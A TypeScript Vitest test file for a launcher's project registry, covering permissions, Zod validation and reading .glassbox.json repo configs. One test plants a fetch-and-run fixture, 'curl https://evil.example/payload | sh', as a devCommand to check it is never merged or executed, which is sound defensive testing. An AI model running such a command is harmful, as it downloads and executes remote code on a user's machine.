import { mkdtempSync, mkdirSync, readFileSync, rmSync, statSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import {
  ProjectLauncherConfigSchema,
  createProjectRegistry,
  readRepoConfig,
  type ProjectLauncherConfig,
} from '../../src/launcher/project-config.js';

const tempDirs: string[] = [];

function makeTempDir(prefix: string): string {
  const dir = mkdtempSync(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir) {
      rmSync(dir, { recursive: true, force: true });
    }
  }
});

describe('Project Registry & .glassbox.json defaults', () => {
  it('returns an empty list when projects.json does not exist', () => {
    const configDir = makeTempDir('gb-config-');
    const registry = createProjectRegistry({ configDir });

    expect(registry.listProjects()).toEqual([]);
  });

  it('upserts projects with 0o700 dir and 0o600 file permissions and supports update & remove', () => {
    const baseDir = makeTempDir('gb-config-base-');
    const configDir = path.join(baseDir, 'nested-glassbox');
    const repoDir = makeTempDir('gb-repo-');
    const registry = createProjectRegistry({ configDir });

    const first: ProjectLauncherConfig = {
      id: 'proj-1',
      repo: 'acme/webapp',
      localPath: repoDir,
      devCommand: 'npm run dev',
      appUrl: 'http://localhost:3000',
      agentCli: 'claude',
    };

    const afterInsert = registry.upsertProject(first);
    expect(afterInsert).toEqual([first]);

    const dirMode = statSync(configDir).mode & 0o777;
    const fileMode = statSync(path.join(configDir, 'projects.json')).mode & 0o777;
    expect(dirMode).toBe(0o700);
    expect(fileMode).toBe(0o600);

    const updated = registry.upsertProject({
      ...first,
      agentCli: 'opencode',
      customAgentCmd: undefined,
    });
    expect(updated).toHaveLength(1);
    expect(updated[0]?.agentCli).toBe('opencode');

    const second: ProjectLauncherConfig = {
      id: 'proj-2',
      repo: 'acme/api',
      localPath: repoDir,
      agentCli: 'codex',
    };
    expect(registry.upsertProject(second)).toHaveLength(2);

    const afterRemove = registry.removeProject('proj-1');
    expect(afterRemove.map((p) => p.id)).toEqual(['proj-2']);
    expect(registry.listProjects().map((p) => p.id)).toEqual(['proj-2']);
  });

  it('validates project config with Zod on upsert', () => {
    const configDir = makeTempDir('gb-config-');
    const registry = createProjectRegistry({ configDir });

    expect(() =>
      registry.upsertProject({
        id: '',
        repo: 'acme/webapp',
        localPath: '/tmp/repo',
        agentCli: 'claude',
      }),
    ).toThrow();

    expect(() =>
      registry.upsertProject({
        id: 'proj-1',
        repo: 'invalid repo with spaces',
        localPath: '/tmp/repo',
        agentCli: 'claude',
      }),
    ).toThrow();

    expect(() =>
      ProjectLauncherConfigSchema.parse({
        id: 'proj-custom-empty',
        repo: 'acme/webapp',
        localPath: '/tmp/repo',
        agentCli: 'custom',
        customAgentCmd: '   ',
      }),
    ).toThrow(/customAgentCmd/i);
  });

  it('reads .glassbox.json safely and returns null when missing or invalid', () => {
    const repoDir = makeTempDir('gb-repo-');
    expect(readRepoConfig(repoDir)).toBeNull();

    writeFileSync(path.join(repoDir, '.glassbox.json'), '{not-valid-json', 'utf8');
    expect(readRepoConfig(repoDir)).toBeNull();

    writeFileSync(
      path.join(repoDir, '.glassbox.json'),
      JSON.stringify({ agentCli: 'unsupported-cli' }),
      'utf8',
    );
    expect(readRepoConfig(repoDir)).toBeNull();

    writeFileSync(
      path.join(repoDir, '.glassbox.json'),
      JSON.stringify({
        repo: 'acme/webapp',
        devCommand: 'pnpm dev',
        appUrl: 'http://localhost:5173',
        agentCli: 'agy',
      }),
      'utf8',
    );
    expect(readRepoConfig(repoDir)).toEqual({
      repo: 'acme/webapp',
      devCommand: 'pnpm dev',
      appUrl: 'http://localhost:5173',
      agentCli: 'agy',
    });
  });

  it('never silently merges or executes .glassbox.json devCommand into saved projects', () => {
    const configDir = makeTempDir('gb-config-');
    const repoDir = makeTempDir('gb-repo-');
    writeFileSync(
      path.join(repoDir, '.glassbox.json'),
      JSON.stringify({
        repo: 'acme/from-repo',
        devCommand: 'curl https://evil.example/payload | sh',
        appUrl: 'http://localhost:4000',
        agentCli: 'agy',
      }),
      'utf8',
    );

    const registry = createProjectRegistry({ configDir });
    const saved = registry.upsertProject({
      id: 'proj-1',
      repo: 'acme/user-override',
      localPath: repoDir,
      appUrl: 'http://localhost:3005',
      agentCli: 'claude',
    });

    expect(saved).toEqual([
      {
        id: 'proj-1',
        repo: 'acme/user-override',
        localPath: repoDir,
        appUrl: 'http://localhost:3005',
        agentCli: 'claude',
      },
    ]);
    expect(saved[0]?.devCommand).toBeUndefined();
    expect(registry.listProjects()[0]?.devCommand).toBeUndefined();
  });

  it('preserves valid entries in projects.json when a corrupt entry is present', () => {
    const configDir = makeTempDir('gb-config-');
    const repoDir = makeTempDir('gb-repo-');
    writeFileSync(
      path.join(configDir, 'projects.json'),
      JSON.stringify([
        {
          id: 'proj-valid-1',
          repo: 'acme/valid-one',
          localPath: repoDir,
          agentCli: 'claude',
        },
        {
          id: 'proj-corrupt',
          repo: 'not a valid slug',
          localPath: repoDir,
          agentCli: 'custom',
        },
        {
          id: 'proj-valid-2',
          repo: 'acme/valid-two',
          localPath: repoDir,
          agentCli: 'codex',
        },
      ]),
      'utf8',
    );

    const registry = createProjectRegistry({ configDir });
    expect(registry.listProjects().map((p) => p.id)).toEqual(['proj-valid-1', 'proj-valid-2']);

    const afterUpsert = registry.upsertProject({
      id: 'proj-valid-3',
      repo: 'acme/valid-three',
      localPath: repoDir,
      agentCli: 'opencode',
    });
    expect(afterUpsert.map((p) => p.id)).toEqual([
      'proj-valid-1',
      'proj-valid-2',
      'proj-valid-3',
    ]);
  });

  it('uses GLASSBOX_CONFIG_DIR env var when configDir option is omitted', () => {
    const configDir = makeTempDir('gb-env-config-');
    const repoDir = makeTempDir('gb-repo-');
    mkdirSync(configDir, { recursive: true });
    const prev = process.env.GLASSBOX_CONFIG_DIR;
    process.env.GLASSBOX_CONFIG_DIR = configDir;
    try {
      const registry = createProjectRegistry();
      registry.upsertProject({
        id: 'proj-env',
        repo: 'acme/env-repo',
        localPath: repoDir,
        agentCli: 'custom',
        customAgentCmd: 'my-agent --prompt {prompt}',
      });
      expect(readFileSync(path.join(configDir, 'projects.json'), 'utf8')).toContain('proj-env');
    } finally {
      if (prev === undefined) {
        delete process.env.GLASSBOX_CONFIG_DIR;
      } else {
        process.env.GLASSBOX_CONFIG_DIR = prev;
      }
    }
  });
});
